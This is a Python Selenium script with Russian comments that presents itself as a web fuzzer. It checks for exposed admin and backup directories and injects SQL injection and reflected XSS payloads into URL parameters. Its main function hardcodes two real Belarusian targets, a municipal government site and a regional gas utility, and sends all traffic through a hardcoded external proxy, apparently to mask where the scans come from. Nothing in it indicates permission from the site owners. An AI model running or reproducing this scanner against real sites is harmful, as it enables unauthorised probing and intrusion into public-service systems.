#!/usr/bin/env python3
"""
Selenium-based Web Fuzzer
Запуск ТОЛЬКО из кода (без CLI)

Функционал:
- Проверка внутренних директорий
- SQLi (error-based)
- Отражённый XSS
- HTTP-коды через fetch()
- Поддержка HTTP-прокси
"""

from urllib.parse import urljoin, urlparse, parse_qs, urlencode

from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.common.exceptions import WebDriverException


# ==================== Конфигурация ====================

COMMON_PATHS = [
    "/admin",
    "/backup",
    "/config",
    "/uploads",
    "/internal",
    "/sitemap.xml"
]

SQLI_PAYLOADS = [
    "'",
    "\"",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
]

SQL_ERROR_SIGNATURES = [
    "sql syntax",
    "mysql",
    "sqlite",
    "postgresql",
    "oracle",
    "odbc",
    "syntax error",
    "unclosed quotation mark",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><svg/onload=alert(1)>",
]

PAGE_LOAD_TIMEOUT = 10


# ==================== Вспомогательные ====================

def print_section(title: str):
    print("\n" + "=" * 70)
    print(title)
    print("=" * 70)


def create_driver(proxy: str | None):
    """
    Создание Selenium WebDriver с поддержкой прокси
    """
    options = Options()

    if proxy:
        options.add_argument(f"--proxy-server={proxy}")

    try:
        driver = webdriver.Chrome(options=options)
        driver.set_page_load_timeout(PAGE_LOAD_TIMEOUT)
        return driver
    except WebDriverException as e:
        raise RuntimeError(f"Не удалось запустить WebDriver: {e}")


def fetch_via_browser(driver, url: str) -> dict:
    """
    Выполняет HTTP GET через fetch() в браузере
    Возвращает:
    {
        status: int | None,
        body: str
    }
    """
    script = """
    const url = arguments[0];
    const callback = arguments[1];

    fetch(url, { credentials: 'include' })
        .then(resp =>
            resp.text().then(text => callback({
                status: resp.status,
                body: text
            }))
        )
        .catch(err => callback({
            status: null,
            body: String(err)
        }));
    """
    return driver.execute_async_script(script, url)


# ==================== Проверки ====================

def check_directories(driver, base_url: str):
    print_section("Проверка внутренних директорий")

    for path in COMMON_PATHS:
        url = urljoin(base_url.rstrip("/") + "/", path.lstrip("/"))
        result = fetch_via_browser(driver, url)

        status = result.get("status")
        if status is None:
            print(f"[DIR] {url} -> ошибка запроса")
        else:
            print(f"[DIR] {url} -> HTTP {status}")


def check_sqli(driver, base_url: str):
    print_section("SQL-инъекции (error-based)")

    parsed = urlparse(base_url)
    params = parse_qs(parsed.query) or {"id": ["1"]}

    for param in params:
        for payload in SQLI_PAYLOADS:
            test_params = params.copy()
            test_params[param] = payload

            query = urlencode(test_params, doseq=True)
            test_url = parsed._replace(query=query).geturl()

            result = fetch_via_browser(driver, test_url)
            body = result.get("body", "").lower()

            for sig in SQL_ERROR_SIGNATURES:
                if sig in body:
                    print(
                        "[SQLi?] Возможная SQL-ошибка\n"
                        f"        URL: {test_url}\n"
                        f"        Признак: {sig}"
                    )
                    break


def check_xss(driver, base_url: str):
    print_section("Отражённый XSS")

    parsed = urlparse(base_url)
    params = parse_qs(parsed.query) or {"q": ["test"]}

    for param in params:
        for payload in XSS_PAYLOADS:
            test_params = params.copy()
            test_params[param] = payload

            query = urlencode(test_params, doseq=True)
            test_url = parsed._replace(query=query).geturl()

            result = fetch_via_browser(driver, test_url)
            body = result.get("body", "")

            if payload in body:
                print(
                    "[XSS?] Возможное отражение payload\n"
                    f"       URL: {test_url}\n"
                    f"       Payload: {payload}"
                )


# ==================== Публичный API ====================

def run_fuzzer(target_url: str, proxy: str | None = None):
    """
    Основная функция запуска фаззера

    :param target_url: целевой URL
    :param proxy: прокси вида http://127.0.0.1:8080
    """
    print_section("Запуск Selenium-фаззера")
    print(f"Цель: {target_url}")
    if proxy:
        print(f"Прокси: {proxy}")

    driver = create_driver(proxy)

    try:
        check_directories(driver, target_url)
        check_sqli(driver, target_url)
        check_xss(driver, target_url)
    finally:
        driver.quit()

    print_section("Готово")
    print("Фаззинг завершён.")


def main():
    proxy='190.104.26.227:33638'
    target_list = ['https://cherven.gov.by', 'https://gomeloblgaz.by']

    for target in target_list:
        run_fuzzer(
            target_url= target,
            proxy=proxy
        )

if __name__ == "__main__":
    main()
